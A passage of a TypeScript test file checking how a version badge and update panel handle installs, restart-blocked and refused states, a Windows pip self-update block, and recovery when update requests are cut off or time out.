    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
    await act(async () => { await vi.advanceTimersByTimeAsync(0); });
    fireEvent.click(screen.getByTitle('v3.2.6'));
    await act(async () => { await vi.advanceTimersByTimeAsync(0); });

    // Outage times out after the bounded reconnect window.
    api.getVersion.mockRejectedValue(new Error('offline'));
    await act(async () => { await vi.advanceTimersByTimeAsync(125_000); });
    expect(screen.getByText(i18n.t('update.failure.timeout.title'))).toBeTruthy();

    // Manager clicks Check (takes sendControl('check')), host answers 409 update_in_progress,
    // and the fallback /api/version read returns the same still-running install.
    api.requestUpdateControl.mockResolvedValueOnce({ ok: false, error: 'update_in_progress' });
    api.getVersion.mockResolvedValue(sameInstall);
    fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.check') }));
    await act(async () => { await vi.advanceTimersByTimeAsync(0); });

    // Timeout clears and fast follow resumes without requiring a separate focus event.
    expect(screen.queryByText(i18n.t('update.failure.timeout.title'))).toBeNull();
    expect(screen.getByText(i18n.t('update.status.restartingHost'))).toBeTruthy();
    expect(screen.getByTitle('v3.2.6').querySelector('.animate-spin')).toBeTruthy();
    api.getVersion.mockResolvedValue(managedHost({ install: null, remote_request: null }));
    await act(async () => { await vi.advanceTimersByTimeAsync(3000); });
    expect(screen.getByText(i18n.t('update.status.available'))).toBeTruthy();
  });

  it('keeps the loaded UI version baseline across non-receive reads so background reads still reload', async () => {
    authorization.capabilities.can_manage_instance = false;
    const reload = vi.fn();
    vi.stubGlobal('location', { ...window.location, reload });
    vi.useFakeTimers();
    api.getVersion.mockResolvedValueOnce(managedHost({ remote_request: null }));

    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
    await act(async () => { await vi.advanceTimersByTimeAsync(0); });
    fireEvent.click(screen.getByTitle('v3.2.6'));
    await act(async () => { await vi.advanceTimersByTimeAsync(0); });

    // Clicking Check reads the new runtime version via checkVersion() without going through receive.
    const upgraded = managedHost({
      current: '3.2.7', desktop_version: '3.2.7', latest: '3.2.7', has_update: false,
      phase: 'current', remote_request: null, install: null,
    });
    api.getVersion.mockResolvedValue(upgraded);
    fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.check') }));
    await act(async () => { await vi.advanceTimersByTimeAsync(0); });

    // Subsequent background read still compares against the loaded 3.2.6 baseline and reloads the old bundle.
    await act(async () => { await vi.advanceTimersByTimeAsync(15_000); });
    expect(reload).toHaveBeenCalledOnce();
  });

  it('shows host-started progress at phone width and keeps host native Desktop independent', async () => {
    viewport.desktop = false;
    authorization.capabilities.can_manage_instance = false;
    api.getVersion.mockResolvedValue(managedHost({
      install: { phase: 'installing', target: '3.2.7', started_at: startedAt },
    }));
    await openBrowserPopup('v3.2.6');
    expect(screen.getByText(i18n.t('update.status.installing'))).toBeTruthy();
    expect(screen.queryByRole('button', { name: i18n.t('update.action.update') })).toBeNull();
    expect(screen.queryByText(i18n.t('dashboard.desktopManagedUpdateMemberHint'))).toBeNull();
    cleanup();

    // Host's own Desktop keeps its native progress and never runs managed idle polls.
    viewport.desktop = true;
    vi.useFakeTimers();
    desktopInvoke.mockImplementation(async (command: string) => {
      if (command === 'desktop_update_state') {
        return {
          phase: 'downloading', latest: '3.2.7', channel: 'stable', skippedVersion: null, interactive: true,
          remoteRequest: { requestId: 'r', target: '3.2.7', phase: 'downloading', progress: 42, errorCode: null, updatedAt: startedAt },
        };
      }
      return defaultDesktopInvoke(command);
    });
    renderInShell('3.2.6', '3.2.6', '3.2.7', true, managedHost({
      install: { phase: 'installing', target: '3.2.7', started_at: startedAt },
    }));
    await act(async () => { await vi.advanceTimersByTimeAsync(0); });
    const nativeCalls = api.getVersion.mock.calls.length;
    await act(async () => { await vi.advanceTimersByTimeAsync(30_000); });
    expect(api.getVersion).toHaveBeenCalledTimes(nativeCalls);
    fireEvent.click(screen.getByTitle('v3.2.6'));
    await act(async () => { await vi.advanceTimersByTimeAsync(0); });
    expect(screen.getByText(i18n.t('update.status.downloadingProgress', { progress: 42 }))).toBeTruthy();
  });

  it('offers the existing Restart action when standalone upgrade_result is installed_restart_blocked', async () => {
    const control = vi.fn(async () => ({ ok: true, action: 'restart' }));
    api.getVersion.mockResolvedValue({
      current: '3.2.10',
      latest: '3.2.11',
      has_update: true,
      error: null,
      install: null,
      upgrade_result: {
        state: 'installed_restart_blocked',
        installed_version: '3.2.11',
        running_version: '3.2.10',
      },
    });
    render(
      <StatusContext.Provider value={{ status: { state: 'running' }, health: true, refreshStatus: async () => null, control }}>
        <I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>
      </StatusContext.Provider>,
    );
    const trigger = await screen.findByTitle('v3.2.10');
    fireEvent.click(trigger);
    expect(await screen.findByText(i18n.t('update.status.restartBlocked'))).toBeTruthy();
    expect(screen.queryByText(i18n.t('update.failure.install.title'))).toBeNull();
    fireEvent.click(screen.getByRole('button', { name: i18n.t('common.restart') }));
    await waitFor(() => expect(control).toHaveBeenCalledWith('restart'));
  });

  it('keeps the blocked message in place and shows existing restartRefused copy when Restart is refused', async () => {
    const refused = Object.assign(new Error('refused'), { code: 'restart_refused' });
    const control = vi.fn(async () => { throw refused; });
    api.getVersion.mockResolvedValue({
      current: '3.2.10',
      latest: '3.2.11',
      has_update: true,
      error: null,
      install: null,
      upgrade_result: {
        state: 'installed_restart_blocked',
        installed_version: '3.2.11',
        running_version: '3.2.10',
      },
    });
    render(
      <StatusContext.Provider value={{ status: { state: 'running' }, health: true, refreshStatus: async () => null, control }}>
        <I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>
      </StatusContext.Provider>,
    );
    const trigger = await screen.findByTitle('v3.2.10');
    fireEvent.click(trigger);
    expect(await screen.findByText(i18n.t('update.status.restartBlocked'))).toBeTruthy();
    fireEvent.click(screen.getByRole('button', { name: i18n.t('common.restart') }));
    expect(await screen.findByText(i18n.t('settings.restartRefused'))).toBeTruthy();
    expect(screen.getByText(i18n.t('update.status.restartBlocked'))).toBeTruthy();
  });
});

describe('Windows pip self-update block contract', () => {
  const blockedSnapshot = windowsPipFixture.snapshot as VersionInfo;
  const refusalResponse = windowsPipFixture.refusal as UpgradeResult;
  const staleOffer: VersionInfo = {
    current: '3.2.12',
    latest: '3.2.13',
    has_update: true,
    error: null,
    build: { kind: 'package' },
    install: null,
    prereleases: false,
    auto_update: true,
    host_actions: ['check', 'prereleases', 'auto_update', 'install'],
  };

  it('keeps the copied fixture byte-identical to tests/fixtures/windows_pip_self_update.json', () => {
    const here = dirname(fileURLToPath(import.meta.url));
    const uiCopy = readFileSync(resolve(here, 'update/__fixtures__/windows_pip_self_update.json'), 'utf8');
    const backendFixture = readFileSync(resolve(here, '../../../tests/fixtures/windows_pip_self_update.json'), 'utf8');
    expect(uiCopy).toBe(backendFixture);
  });

  it('shows the backend message with tappable avibe.bot link, Latest version label, no dot, no auto-update row, and no Update button on initial read', async () => {
    // Pins self_update_block itself even when host_actions explicitly includes 'install'.
    api.getVersion.mockResolvedValueOnce({
      ...blockedSnapshot,
      host_actions: ['check', 'prereleases', 'auto_update', 'install'],
    });
    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);

    const chip = await screen.findByTitle('v3.2.12');
    expect(chip.className).not.toContain('gold');
    expect(chip.querySelector('.bg-gold')).toBeNull();

    fireEvent.click(chip);
    const link = await screen.findByRole('link', { name: 'https://avibe.bot/#download' });
    expect(link.getAttribute('href')).toBe('https://avibe.bot/#download');
    expect(screen.getByRole('status').querySelector('p')?.textContent).toBe(blockedSnapshot.self_update_block!.message);
    expect(screen.getByText(i18n.t('update.row.latest'))).toBeTruthy();
    expect(screen.queryByText(i18n.t('update.row.offered'))).toBeNull();
    expect(screen.getByText(i18n.t('update.setting.prereleases'))).toBeTruthy();
    expect(screen.queryByText(i18n.t('update.setting.autoUpdate'))).toBeNull();
    expect(screen.getByText('3.2.13')).toBeTruthy();
    expect(screen.queryByRole('button', { name: i18n.t('update.action.update') })).toBeNull();
    expect(screen.queryByRole('button', { name: i18n.t('update.action.retry') })).toBeNull();
    expect(api.doUpgrade).not.toHaveBeenCalled();
  });

  it('shows ordinary up-to-date status and hides auto-update when blocked snapshot has no update, and ignores empty/blank blocks', async () => {
    api.getVersion.mockResolvedValueOnce({ ...blockedSnapshot, has_update: false, latest: '3.2.12' });
    const upToDateView = render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
    fireEvent.click(await screen.findByTitle('v3.2.12'));
    expect(await screen.findByText(i18n.t('update.status.current'))).toBeTruthy();
    expect(screen.queryByRole('link', { name: 'https://avibe.bot/#download' })).toBeNull();
    expect(screen.queryByText(i18n.t('update.setting.autoUpdate'))).toBeNull();
    upToDateView.unmount();

    // Empty/blank self_update_block leaves the ordinary offer, Update button, and chip dot intact.
    api.getVersion.mockResolvedValueOnce({
      ...blockedSnapshot,
      self_update_block: { code: 'x', message: '   ' },
    });
    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
    const chip = await screen.findByTitle('v3.2.12');
    expect(chip.className).toContain('gold');
    expect(chip.querySelector('.bg-gold')).toBeTruthy();
    fireEvent.click(chip);
    expect(await screen.findByRole('button', { name: i18n.t('update.action.update') })).toBeTruthy();
    expect(screen.getByText(i18n.t('update.row.offered'))).toBeTruthy();
  });

  it('removes Update and clears a stale install_failed Retry result when a refresh returns self_update_block', async () => {
    api.getVersion.mockResolvedValueOnce(staleOffer);
    api.doUpgrade.mockResolvedValueOnce({
      ok: false,
      message: 'Upgrade failed',
      output: null,
      restarting: false,
      upgrade_result: { state: 'install_failed', installed_version: null, running_version: '3.2.12' },
    });
    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);

    const chip = await screen.findByTitle('v3.2.12');
    expect(chip.className).toContain('gold');
    expect(chip.querySelector('.bg-gold')).toBeTruthy();

    fireEvent.click(chip);
    fireEvent.click(await screen.findByRole('button', { name: i18n.t('update.action.update') }));
    // Stale install_failed result puts Retry on screen.
    expect(await screen.findByRole('button', { name: i18n.t('update.action.retry') })).toBeTruthy();

    // Refresh returns self_update_block: clears stale upgradeResult, removes Retry/Update and the chip dot.
    api.requestUpdateControl.mockResolvedValueOnce({ ok: true, snapshot: blockedSnapshot });
    fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.check') }));

    expect(await screen.findByRole('link', { name: 'https://avibe.bot/#download' })).toBeTruthy();
    expect(screen.queryByRole('button', { name: i18n.t('update.action.update') })).toBeNull();
    expect(screen.queryByRole('button', { name: i18n.t('update.action.retry') })).toBeNull();
    expect(chip.className).not.toContain('gold');
    expect(chip.querySelector('.bg-gold')).toBeNull();
  });

  it('replaces Update with refusal message, persists across close/reopen and check, and keeps unknown refusal codes as Update failed', async () => {
    api.getVersion.mockResolvedValueOnce(staleOffer);
    api.doUpgrade.mockResolvedValueOnce(refusalResponse);
    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);

    const chip = await screen.findByTitle('v3.2.12');
    fireEvent.click(chip);
    fireEvent.click(await screen.findByRole('button', { name: i18n.t('update.action.update') }));

    expect(api.doUpgrade).toHaveBeenCalledOnce();
    expect(await screen.findByRole('link', { name: 'https://avibe.bot/#download' })).toBeTruthy();
    expect(screen.queryByText(i18n.t('update.failure.install.title'))).toBeNull();
    expect(screen.queryByRole('button', { name: i18n.t('update.action.update') })).toBeNull();
    expect(screen.queryByRole('button', { name: i18n.t('update.action.retry') })).toBeNull();
    expect(chip.className).not.toContain('gold');

    // Closing and reopening the panel still shows the note and no Update button.
    fireEvent.click(screen.getByRole('button', { name: i18n.t('common.close') }));
    expect(screen.queryByRole('dialog')).toBeNull();
    fireEvent.click(chip);
    expect(await screen.findByRole('link', { name: 'https://avibe.bot/#download' })).toBeTruthy();
    expect(screen.queryByRole('button', { name: i18n.t('update.action.update') })).toBeNull();

    // A following explicit check returning the block keeps the note and no Update button.
    api.requestUpdateControl.mockResolvedValueOnce({ ok: true, snapshot: blockedSnapshot });
    fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.check') }));
    expect(await screen.findByRole('link', { name: 'https://avibe.bot/#download' })).toBeTruthy();
    expect(screen.queryByRole('button', { name: i18n.t('update.action.update') })).toBeNull();
  });

  it('keeps Update failed with Retry when POST /api/upgrade returns an unknown refusal code', async () => {
    api.getVersion.mockResolvedValueOnce(staleOffer);
    api.doUpgrade.mockResolvedValueOnce({
      ok: false,
      code: 'some_unknown_refusal',
      message: 'Unexpected failure.',
      output: null,
      restarting: false,
    } as UpgradeResult);
    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);

    fireEvent.click(await screen.findByTitle('v3.2.12'));
    fireEvent.click(await screen.findByRole('button', { name: i18n.t('update.action.update') }));

    expect(await screen.findByText(i18n.t('update.failure.install.title'))).toBeTruthy();
    expect(screen.getByRole('button', { name: i18n.t('update.action.retry') })).toBeTruthy();
  });

  it('says that too many programs are running when POST /api/upgrade names process_limit', async () => {
    api.getVersion.mockResolvedValueOnce(staleOffer);
    api.doUpgrade.mockResolvedValueOnce({
      ok: false,
      message: 'Upgrade failed',
      output: null,
      restarting: false,
      upgrade_result: { state: 'install_failed', installed_version: null, running_version: '3.2.12' },
      install_failure: 'process_limit',
    } as UpgradeResult);
    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);

    fireEvent.click(await screen.findByTitle('v3.2.12'));
    fireEvent.click(await screen.findByRole('button', { name: i18n.t('update.action.update') }));

    expect(await screen.findByText(i18n.t('update.failure.process-limit.title'))).toBeTruthy();
    expect(screen.queryByText(i18n.t('update.failure.install.title'))).toBeNull();
    expect(screen.getByRole('button', { name: i18n.t('update.action.update') })).toBeTruthy();
  });

  it('hides the paused automatic-update note when toggled off and keeps it cleared when toggled back on', async () => {
    api.getVersion.mockResolvedValueOnce({
      current: '3.2.12',
      latest: '3.2.13',
      has_update: true,
      error: null,
      prereleases: false,
      auto_update: true,
      host_actions: ['check', 'prereleases', 'auto_update', 'install'],
      build: { kind: 'package' },
      install: null,
      auto_update_status: {
        state: 'paused',
        target_version: '3.2.13',
        count: 3,
        reason: 'install_failed',
        next_attempt_at: null,
      },
    });
    api.getConfig.mockResolvedValueOnce({ update: { auto_update: true, prereleases: false } });
    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);

    fireEvent.click(await screen.findByTitle('v3.2.12'));
    expect(await screen.findByText(i18n.t('update.status.autoUpdatePaused'))).toBeTruthy();

    const toggle = screen.getByRole('switch', { name: i18n.t('update.setting.autoUpdate') });
    fireEvent.click(toggle);
    await vi.waitFor(() => expect(screen.queryByText(i18n.t('update.status.autoUpdatePaused'))).toBeNull());
    expect(screen.getByText(i18n.t('update.status.available'))).toBeTruthy();

    // Turning auto-update back on in the same open panel keeps the cleared pause hidden.
    fireEvent.click(screen.getByRole('switch', { name: i18n.t('update.setting.autoUpdate') }));
    await vi.waitFor(() => expect(screen.getByRole('switch', { name: i18n.t('update.setting.autoUpdate') }).getAttribute('aria-checked')).toBe('true'));
    expect(screen.queryByText(i18n.t('update.status.autoUpdatePaused'))).toBeNull();
    expect(screen.getByText(i18n.t('update.status.available'))).toBeTruthy();
  });

  it.each([
    ['gateway 524 HTML cut after 2 minutes', () => new ApiError('Upgrade request failed', 524, null)],
    ['network cut after 2 minutes', () => new TypeError('Failed to fetch')],
  ] as const)('follows a running install instead of failing when /api/upgrade hits %s', async (_label, makeCutError) => {
    vi.useFakeTimers();
    const reload = vi.fn();
    const origLocation = window.location;
    Object.defineProperty(window, 'location', { configurable: true, value: { ...origLocation, reload } });
    try {
      const base = {
        current: '3.2.12',
        latest: '3.2.13',
        has_update: true,
        error: null,
        prereleases: false,
        auto_update: true,
        host_actions: ['check', 'prereleases', 'auto_update', 'install'],
        build: { kind: 'package' as const },
        install: null,
      };
      const running = {
        ...base,
        install: { phase: 'installing' as const, target: '3.2.13', started_at: '2026-12-23T00:00:00Z' },
      };
      api.getVersion
        .mockResolvedValueOnce(base)
        .mockResolvedValueOnce(running)
        .mockResolvedValueOnce({ ...base, current: '3.2.13', has_update: false, install: null });
      api.getConfig.mockResolvedValue({ update: { auto_update: true, prereleases: false } });
      // Stand-in cuts POST /api/upgrade after 2 minutes while the install keeps running.
      api.doUpgrade.mockImplementationOnce(() => new Promise((_resolve, reject) => {
        window.setTimeout(() => reject(makeCutError()), 2 * 60_000);
      }));

      render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
      await act(async () => { await vi.advanceTimersByTimeAsync(0); });
      fireEvent.click(screen.getByTitle('v3.2.12'));
      fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.update') }));

      // At 2 minutes the cut request reads /api/version once, sees the live install,
      // and keeps showing Installing without flashing "The update didn't finish".
      await act(async () => { await vi.advanceTimersByTimeAsync(2 * 60_000); });
      expect(screen.getByText(i18n.t('update.status.installing'))).toBeTruthy();
      expect(screen.queryByText(i18n.t('update.failure.install.title'))).toBeNull();

      // Next follow poll observes the new version and reloads into it.
      await act(async () => { await vi.advanceTimersByTimeAsync(3_000); });
      expect(reload).toHaveBeenCalledTimes(1);
    } finally {
      Object.defineProperty(window, 'location', { configurable: true, value: origLocation });
      vi.useRealTimers();
    }
  });

  it('reports done when a cut /api/upgrade finds the new version already running, and keeps real failures failed', async () => {
    const base = {
      current: '3.2.12',
      latest: '3.2.13',
      has_update: true,
      error: null,
      prereleases: false,
      auto_update: true,
      host_actions: ['check', 'prereleases', 'auto_update', 'install'],
      build: { kind: 'package' as const },
      install: null,
    };
    api.getConfig.mockResolvedValue({ update: { auto_update: true, prereleases: false } });

    // Case 1: cut request, single version read sees the new version already running -> done & reload.
    const reload = vi.fn();
    const origLocation = window.location;
    Object.defineProperty(window, 'location', { configurable: true, value: { ...origLocation, reload } });
    try {
      api.getVersion
        .mockResolvedValueOnce(base)
        .mockResolvedValueOnce({ ...base, current: '3.2.13', has_update: false, install: null });
      api.doUpgrade.mockRejectedValueOnce(new ApiError('Upgrade request failed', 524, null));
      const first = render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
      fireEvent.click(await screen.findByTitle('v3.2.12'));
      fireEvent.click(await screen.findByRole('button', { name: i18n.t('update.action.update') }));
      expect(await screen.findByText(i18n.t('update.status.updatedTo', { version: '3.2.13' }))).toBeTruthy();
      expect(screen.queryByText(i18n.t('update.failure.install.title'))).toBeNull();
      expect(reload).toHaveBeenCalledTimes(1);
      first.unmount();
    } finally {
      Object.defineProperty(window, 'location', { configurable: true, value: origLocation });
    }

    // Case 2: Avibe explicitly answers ok: false -> stays failed without calling /api/version.
    api.getVersion.mockClear();
    api.getVersion.mockResolvedValueOnce(base);
    api.doUpgrade.mockResolvedValueOnce({ ok: false, message: 'Upgrade failed.', output: null, restarting: false });
    const second = render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
    fireEvent.click(await screen.findByTitle('v3.2.12'));
    fireEvent.click(await screen.findByRole('button', { name: i18n.t('update.action.update') }));
    expect(await screen.findByText(i18n.t('update.failure.install.title'))).toBeTruthy();
    expect(api.getVersion).toHaveBeenCalledTimes(1);
    second.unmount();

    // Case 3: cut request, single version read shows no install on the old version -> stays failed.
    api.getVersion.mockClear();
    api.getVersion.mockResolvedValueOnce(base).mockResolvedValueOnce(base);
    api.doUpgrade.mockRejectedValueOnce(new TypeError('Failed to fetch'));
    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
    fireEvent.click(await screen.findByTitle('v3.2.12'));
    fireEvent.click(await screen.findByRole('button', { name: i18n.t('update.action.update') }));
    expect(await screen.findByText(i18n.t('update.failure.install.title'))).toBeTruthy();
    expect(api.getVersion).toHaveBeenCalledTimes(2);
  });

  describe('repeated or unanswered update request recovery', () => {
    const base = {
      current: '3.2.12', latest: '3.2.13', has_update: true, error: null, prereleases: false, auto_update: true,
      host_actions: ['check', 'prereleases', 'auto_update', 'install'], build: { kind: 'package' as const }, install: null,
    };
    const restartingInfo = { ...base, install: { phase: 'restarting' as const, target: '3.2.13', started_at: '2026-12-23T00:00:00Z' } };
    const running = { ...base, install: { phase: 'installing' as const, target: '3.2.13', started_at: '2026-12-23T00:00:00Z' } };
    const done = { ...base, current: '3.2.13', has_update: false, install: null };
    const failed = () => screen.queryByText(i18n.t('update.failure.install.title'));
    async function press(
      reads: Array<() => Promise<unknown>>,
      answer: () => Promise<UpgradeResult>,
      defaultRead: unknown = done,
    ) {
      await import('./update/UpdatePanel');
      vi.useFakeTimers();
      const reload = vi.fn();
      const origLocation = window.location;
      Object.defineProperty(window, 'location', { configurable: true, value: { ...origLocation, reload } });
      try {
        api.getConfig.mockResolvedValue({ update: { auto_update: true, prereleases: false } });
        api.getVersion.mockReset().mockResolvedValue(defaultRead as never);
        for (const read of [() => Promise.resolve(base), ...reads]) api.getVersion.mockImplementationOnce(read as never);
        api.doUpgrade.mockImplementationOnce(answer);
        render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
        await act(async () => { await vi.advanceTimersByTimeAsync(0); });
        fireEvent.click(screen.getByTitle('v3.2.12'));
        await act(async () => { await vi.advanceTimersByTimeAsync(0); });
        fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.update') }));
        const seen: boolean[] = [];
        for (let i = 0; i < 12; i += 1) {
          await act(async () => { await vi.advanceTimersByTimeAsync(3_000); });
          seen.push(failed() !== null);
        }
        return { seenFailed: seen.some(Boolean), stillFailed: failed() !== null, reloaded: reload.mock.calls.length > 0 };
      } finally {
        Object.defineProperty(window, 'location', { configurable: true, value: origLocation });
        vi.useRealTimers();
      }
    }
    const down = () => Promise.reject(new TypeError('Failed to fetch'));

    it.each(['restart_pending', 'activation_superseded', 'install_locked'])('follows the active update when a repeated request answers %s', async (code) => {
      const result = await press(
        [() => Promise.resolve(restartingInfo), down, down],
        async () => ({ ok: false, code, message: 'x', output: null, restarting: false }),
      );
      expect(result).toEqual({ seenFailed: false, stillFailed: false, reloaded: true });
    });

    it('survives immediate restart outage after restart_pending and reloads when the new version answers', async () => {
      const result = await press(
        [down, down, down],
        async () => ({ ok: false, code: 'restart_pending', message: 'x', output: null, restarting: false }),
      );
      expect(result).toEqual({ seenFailed: false, stillFailed: false, reloaded: true });
    });

    it('reloads as soon as the new version answers after an accepted update, and not into a restart', async () => {
      await import('./update/UpdatePanel');
      vi.useFakeTimers();
      const reload = vi.fn();
      const origLocation = window.location;
      Object.defineProperty(window, 'location', { configurable: true, value: { ...origLocation, reload } });
      try {
        let answers: () => Promise<unknown> = () => Promise.resolve(base);
        api.getConfig.mockResolvedValue({ update: { auto_update: true, prereleases: false } });
        api.getVersion.mockReset().mockImplementation((() => answers()) as never);
        api.doUpgrade.mockResolvedValueOnce({ ok: true, message: 'x', output: null, restarting: true });
        render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
        const pass = (ms: number) => act(async () => { await vi.advanceTimersByTimeAsync(ms); });
        await pass(0);
        fireEvent.click(screen.getByTitle('v3.2.12'));
        await pass(0);
        fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.update') }));
        await pass(3_000);
        answers = down;
        await pass(40_000);
        expect(reload).not.toHaveBeenCalled();
        answers = () => Promise.resolve(done);
        await pass(1_000);
        expect(reload).toHaveBeenCalledTimes(1);
      } finally {
        Object.defineProperty(window, 'location', { configurable: true, value: origLocation });
        vi.useRealTimers();
      }
    });

    it('falls back to failed after two clear reads on the old version when restart_pending ends without updating', async () => {
      const result = await press(
        [() => Promise.resolve(base), () => Promise.resolve(base)],
        async () => ({ ok: false, code: 'restart_pending', message: 'x', output: null, restarting: false }),
        base,
      );
      expect(result).toEqual({ seenFailed: true, stillFailed: true, reloaded: false });
    });

    it('keeps following when the first read after a cut fails too, while the install runs', async () => {
      const result = await press([down, () => Promise.resolve(running), () => Promise.resolve(running)], down as never);
      expect(result).toEqual({ seenFailed: false, stillFailed: false, reloaded: true });
    });

    it('control: follows when the first read after the cut answers immediately', async () => {
      const result = await press([() => Promise.resolve(running), down], down as never);
      expect(result).toEqual({ seenFailed: false, stillFailed: false, reloaded: true });
    });

    it('shows Installing for up to 60 seconds when pressed without any connection, then reports failed', async () => {
      await import('./update/UpdatePanel');
      vi.useFakeTimers();
      try {
        api.getConfig.mockResolvedValue({ update: { auto_update: true, prereleases: false } });
        api.getVersion.mockReset().mockResolvedValueOnce(base).mockRejectedValue(new TypeError('Failed to fetch'));
        api.doUpgrade.mockRejectedValueOnce(new TypeError('Failed to fetch'));
        render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
        await act(async () => { await vi.advanceTimersByTimeAsync(0); });
        fireEvent.click(screen.getByTitle('v3.2.12'));
        await act(async () => { await vi.advanceTimersByTimeAsync(0); });
        fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.update') }));
        await act(async () => { await vi.advanceTimersByTimeAsync(57_000); });
        expect(screen.getByText(i18n.t('update.status.installing'))).toBeTruthy();
        expect(failed()).toBeNull();
        await act(async () => { await vi.advanceTimersByTimeAsync(3_000); });
        expect(failed()).toBeTruthy();
        expect(screen.getByRole('button', { name: i18n.t('update.action.retry') })).toBeTruthy();
      } finally {
        vi.useRealTimers();
      }
    });
  });

  it('marks a cut-recovered install failed after two consecutive clear reads on the old version, and survives a single gap read', async () => {
    vi.useFakeTimers();
    const reload = vi.fn();
    const origLocation = window.location;
    Object.defineProperty(window, 'location', { configurable: true, value: { ...origLocation, reload } });
    try {
      const base = {
        current: '3.2.12',
        latest: '3.2.13',
        has_update: true,
        error: null,
        prereleases: false,
        auto_update: true,
        host_actions: ['check', 'prereleases', 'auto_update', 'install'],
        build: { kind: 'package' as const },
        install: null,
      };
      const running = {
        ...base,
        install: { phase: 'installing' as const, target: '3.2.13', started_at: '2026-12-23T00:00:00Z' },
      };
      api.getConfig.mockResolvedValue({ update: { auto_update: true, prereleases: false } });

      // Subcase 1: followed install fails -> real server answers distinct install: null objects twice -> failed.
      api.getVersion
        .mockResolvedValueOnce({ ...base })
        .mockResolvedValueOnce({ ...running })
        .mockResolvedValueOnce({ ...base })
        .mockResolvedValueOnce({ ...base });
      api.doUpgrade.mockRejectedValueOnce(new ApiError('Upgrade request failed', 524, null));

      const failedView = render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
      await act(async () => { await vi.advanceTimersByTimeAsync(0); });
      fireEvent.click(screen.getByTitle('v3.2.12'));
      fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.update') }));
      await act(async () => { await vi.advanceTimersByTimeAsync(0); });
      expect(screen.getByText(i18n.t('update.status.installing'))).toBeTruthy();

      // 1st clear read on old version: still Installing (no premature failure or "ready to install" flash).
      await act(async () => { await vi.advanceTimersByTimeAsync(3_000); });
      expect(screen.getByText(i18n.t('update.status.installing'))).toBeTruthy();
      expect(screen.queryByText(i18n.t('update.failure.install.title'))).toBeNull();

      // 2nd consecutive clear read on old version: now failed with Retry.
      await act(async () => { await vi.advanceTimersByTimeAsync(3_000); });
      expect(screen.getByText(i18n.t('update.failure.install.title'))).toBeTruthy();
      expect(screen.getByRole('button', { name: i18n.t('update.action.retry') })).toBeTruthy();
      failedView.unmount();

      // Subcase 2: silence (network error) after seeing install never fails and resets clear count;
      // a single clear read gap followed by the new version reloads cleanly without false-failing.
      api.getVersion
        .mockResolvedValueOnce({ ...base })
        .mockResolvedValueOnce({ ...running })
        .mockResolvedValueOnce({ ...base })
        .mockRejectedValueOnce(new TypeError('Failed to fetch'))
        .mockResolvedValueOnce({ ...base })
        .mockResolvedValueOnce({ ...base, current: '3.2.13', has_update: false, install: null });
      api.doUpgrade.mockRejectedValueOnce(new TypeError('Failed to fetch'));

      render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
      await act(async () => { await vi.advanceTimersByTimeAsync(0); });
      fireEvent.click(screen.getByTitle('v3.2.12'));
      fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.update') }));
      await act(async () => { await vi.advanceTimersByTimeAsync(0); });
      // 1st clear read, then transient network error (resets clearReads), then 1st clear read again: still Installing!
      for (let i = 0; i < 3; i += 1) {
        await act(async () => { await vi.advanceTimersByTimeAsync(3_000); });
        expect(screen.getByText(i18n.t('update.status.installing'))).toBeTruthy();
        expect(screen.queryByText(i18n.t('update.failure.install.title'))).toBeNull();
      }
      await act(async () => { await vi.advanceTimersByTimeAsync(3_000); });
      expect(reload).toHaveBeenCalledTimes(1);
    } finally {
      Object.defineProperty(window, 'location', { configurable: true, value: origLocation });
      vi.useRealTimers();
    }
  });

  it('remembers the Update click time across closing and reopening the panel so the slow notice shows right away', async () => {
    vi.useFakeTimers();
    vi.setSystemTime(new Date('2026-12-23T04:00:00Z'));
    try {
      api.getVersion.mockResolvedValueOnce({
        current: '3.2.12',
        latest: '3.2.13',
        has_update: true,
        error: null,
        prereleases: false,
        auto_update: true,
        host_actions: ['check', 'prereleases', 'auto_update', 'install'],
        build: { kind: 'package' },
        install: null,
      });
      api.getConfig.mockResolvedValueOnce({ update: { auto_update: true, prereleases: false } });
      api.doUpgrade.mockImplementationOnce(() => new Promise(() => {}));

      render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
      await act(async () => { await vi.advanceTimersByTimeAsync(0); });

      const badge = screen.getByTitle('v3.2.12');
      fireEvent.click(badge);
      fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.update') }));
      expect(screen.getByText(i18n.t('update.status.installing'))).toBeTruthy();
      expect(screen.queryByText(i18n.t('update.status.installingSlow'))).toBeNull();

      // Close the panel while the upgrade runs, wait 6 minutes, then reopen it.
      fireEvent.click(badge);
      await act(async () => { await vi.advanceTimersByTimeAsync(6 * 60_000); });
      fireEvent.click(badge);
